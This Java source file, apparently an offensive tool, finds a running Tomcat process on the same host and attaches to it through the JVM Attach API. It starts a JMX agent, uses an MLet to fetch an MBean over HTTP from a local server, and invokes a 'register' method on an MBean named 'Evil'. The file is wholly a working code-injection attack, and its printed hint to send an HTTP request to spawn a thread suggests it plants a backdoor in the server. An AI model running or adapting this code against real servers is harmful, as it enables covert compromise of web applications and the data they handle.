package org.example;
import com.sun.tools.attach.VirtualMachine;
import com.sun.tools.attach.VirtualMachineDescriptor;
import javax.management.MBeanServerConnection;
import javax.management.ObjectName;
import javax.management.remote.JMXConnector;
import javax.management.remote.JMXConnectorFactory;
import javax.management.remote.JMXServiceURL;
import java.lang.management.ManagementFactory;
import java.util.Properties;
public class JMXAttacher {
    public static final String RED = "\u001B[31m";
    public static final String GREEN = "\u001B[32m";
    public static final String RESET = "\u001B[0m";
    public static void main(String[] args) {
        try{
            String pid = "";
            String ownPid = ManagementFactory.getRuntimeMXBean().getName().split("@")[0];
            System.out.println("["+GREEN+"+"+RESET+"] Searching for Tomcat process...");
            for (VirtualMachineDescriptor vmd : VirtualMachine.list()){
                if(vmd.displayName().contains("Bootstrap") && !vmd.id().equals(ownPid)){
                    pid = vmd.id();
                }
            }
            if(pid.equals("")){
                System.out.println("["+RED+"-"+RESET+"] Target not found.");
                return;
            }
            System.out.println("["+GREEN+"+"+RESET+"] Tomcat found! Trying to attach to Tomcat...");
            VirtualMachine vm = VirtualMachine.attach(pid);
            vm.startLocalManagementAgent();
            Properties props = vm.getAgentProperties();
            vm.detach();
            System.out.println("["+GREEN+"+"+RESET+"] Attach successful!");
            String connectorAddr = props.getProperty("com.sun.management.jmxremote.localConnectorAddress");
            JMXServiceURL url = new JMXServiceURL(connectorAddr);
            JMXConnector connector = JMXConnectorFactory.connect(url);
            MBeanServerConnection mbeanconn = connector.getMBeanServerConnection();
            ObjectName objectName = new ObjectName("default:type=MLet");
            ObjectName mletObject = new ObjectName("org.example:name=Evil");
            try{
                System.out.println("["+GREEN+"+"+RESET+"] Trying to load the custom MBean...");
                mbeanconn.createMBean("javax.management.loading.MLet", objectName);
                mbeanconn.invoke(objectName, "getMBeansFromURL",
                        new Object[] { "http://localhost:1883/register.mlet" },
                        new String[] { "java.lang.String" });
                System.out.println("["+GREEN+"+"+RESET+"] Invoking the method...");
                System.out.println("["+GREEN+"+"+RESET+"] Dont forget to send an HTTP request (spawn app-thread)!");
                mbeanconn.invoke(mletObject, "register", new Object[0], new String[0]);
                System.out.println("["+GREEN+"+"+RESET+"] "+GREEN+"DONE!"+RESET);
            }finally {
                mbeanconn.unregisterMBean(objectName);
                mbeanconn.unregisterMBean(mletObject);
                connector.close();
            }
        }catch (Exception e){
            System.out.println("["+RED+"-"+RESET+"] Something went wrong...");
            e.printStackTrace();
        }
    }
}